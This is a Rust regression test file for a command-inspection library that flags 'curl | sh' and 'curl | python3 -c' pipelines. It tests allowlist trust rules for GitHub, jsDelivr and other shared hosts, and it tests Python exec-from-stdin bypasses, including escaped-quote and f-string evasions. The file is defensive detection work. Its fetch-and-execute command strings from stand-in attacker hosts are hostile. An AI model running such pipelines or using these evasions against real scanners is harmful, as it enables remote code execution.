//! Regression tests for Round 6 (`MR-41`, `MR-42`, `MR-43`) plus hardened edge cases
//! (short commit SHAs, shallow CDN prefixes, escaped-quote & f-string Python bypasses).

use libminuki::{
    InspectConfig, Severity, inspect, inspect_with_config, is_refused_allowlist_entry,
};

const SHA: &str = "0123456789abcdef0123456789abcdef01234567";

fn flagged(allow: &str, url: &str) -> bool {
    let mut cfg = InspectConfig::default();
    cfg.extra_allowlist = vec![allow.to_string()];
    inspect_with_config(&format!("curl -fsSL https://{url} | sh"), &cfg).severity >= Severity::High
}

#[test]
fn mr41_branches_tags_and_releases_are_trusted() {
    for (allow, url) in [
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/main/install.sh",
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/develop/install.sh",
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/v1.2.0/install.sh",
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/refs/heads/main/install.sh",
        ),
        (
            "github.com/acme/tool",
            "github.com/acme/tool/releases/latest/download/install.sh",
        ),
        (
            "github.com/acme/tool",
            "github.com/acme/tool/raw/main/install.sh",
        ),
        (
            "cdn.jsdelivr.net/gh/acme/tool",
            "cdn.jsdelivr.net/gh/acme/tool/install.sh",
        ),
        (
            "cdn.jsdelivr.net/npm/@acme/tool",
            "cdn.jsdelivr.net/npm/@acme/tool/install.sh",
        ),
        ("mytool.dev", "mytool.dev/install.sh"),
    ] {
        assert!(!flagged(allow, url), "should be trusted: {url}");
    }
    // A commit the maintainer pinned by name is their choice.
    assert!(!flagged(
        &format!("raw.githubusercontent.com/acme/tool/{SHA}"),
        &format!("raw.githubusercontent.com/acme/tool/{SHA}/install.sh"),
    ));
}

#[test]
fn mr41_and_mr42_uncontrolled_paths_and_bare_shared_hosts_are_not_trusted() {
    for (allow, url) in [
        // MR-41: GitHub fork commits (full 40-char AND short 4-6 char SHAs), PR refs, attachments
        (
            "raw.githubusercontent.com/acme/tool",
            format!("raw.githubusercontent.com/acme/tool/{SHA}/x.sh"),
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/deadbe/x.sh".into(),
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/cafe/x.sh".into(),
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool/refs/pull/5/head/x.sh".into(),
        ),
        (
            "raw.githubusercontent.com/acme/tool/refs",
            "raw.githubusercontent.com/acme/tool/refs/pull/5/head/x.sh".into(),
        ),
        (
            "github.com/acme/tool",
            "github.com/acme/tool/files/123/x.sh".into(),
        ),
        (
            "github.com/acme/tool",
            "github.com/acme/tool/raw/refs/pull/5/head/x.sh".into(),
        ),
        (
            "github.com/acme/tool",
            format!("github.com/acme/tool/raw/{SHA}/x.sh"),
        ),
        (
            "github.com/acme/tool",
            "github.com/acme/tool/raw/deadbe/x.sh".into(),
        ),
        (
            "github.com/acme/tool",
            format!("github.com/acme/tool/archive/{SHA}.tar.gz"),
        ),
        (
            "raw.githubusercontent.com/acme/tool",
            "raw.githubusercontent.com/acme/tool-evil/main/x.sh".into(),
        ),
        // MR-42: Shared hosts without a path (or jsDelivr without repo/pkg path)
        (
            "cdn.jsdelivr.net",
            "cdn.jsdelivr.net/gh/attacker/evil/a.sh".into(),
        ),
        (
            "cdn.jsdelivr.net/gh",
            "cdn.jsdelivr.net/gh/attacker/evil/a.sh".into(),
        ),
        (
            "cdn.jsdelivr.net/npm",
            "cdn.jsdelivr.net/npm/evil/a.sh".into(),
        ),
        ("unpkg.com", "unpkg.com/evil/a.sh".into()),
        (
            "huggingface.co",
            "huggingface.co/attacker/evil/resolve/main/a.sh".into(),
        ),
        (
            "git.sr.ht",
            "git.sr.ht/~attacker/evil/blob/main/a.sh".into(),
        ),
        (
            "objects.githubusercontent.com",
            "objects.githubusercontent.com/x/a.sh".into(),
        ),
        (
            "user-images.githubusercontent.com",
            "user-images.githubusercontent.com/a.sh".into(),
        ),
    ] {
        assert!(flagged(allow, &url), "should not be trusted ({allow}): {url}");
    }

    assert!(is_refused_allowlist_entry("github.com"));
    assert!(is_refused_allowlist_entry("cdn.jsdelivr.net"));
    assert!(is_refused_allowlist_entry("cdn.jsdelivr.net/gh"));
    assert!(!is_refused_allowlist_entry("mytool.dev"));
    assert!(!is_refused_allowlist_entry("raw.githubusercontent.com/acme/tool"));
}

#[test]
fn mr43_python_inline_exec_and_quote_escape_bypasses() {
    let run = |code: &str| {
        inspect(&format!("curl -s http://drop.example/a | python3 -c '{code}'")).severity
            >= Severity::High
    };
    for code in [
        "import sys,subprocess;subprocess.run(sys.stdin.read(),shell=True)",
        "import sys;from subprocess import run;run(sys.stdin.read(),shell=True)",
        "import sys,subprocess as p;p.run(sys.stdin.read(),shell=True)",
        "import sys;from os import system as s;s(sys.stdin.read())",
        "import sys;exec (sys.stdin.read())",
        // Hardening against naive quote stripping: escaped quote + f-string!
        r#"import sys;a="\"";exec(sys.stdin.read())"#,
        r#"import sys;f"{exec(sys.stdin.read())}""#,
    ] {
        assert!(run(code), "missed: {code}");
    }
    assert!(!run(
        r#"import json,sys;print(json.load(sys.stdin)["system"])"#
    ));
}
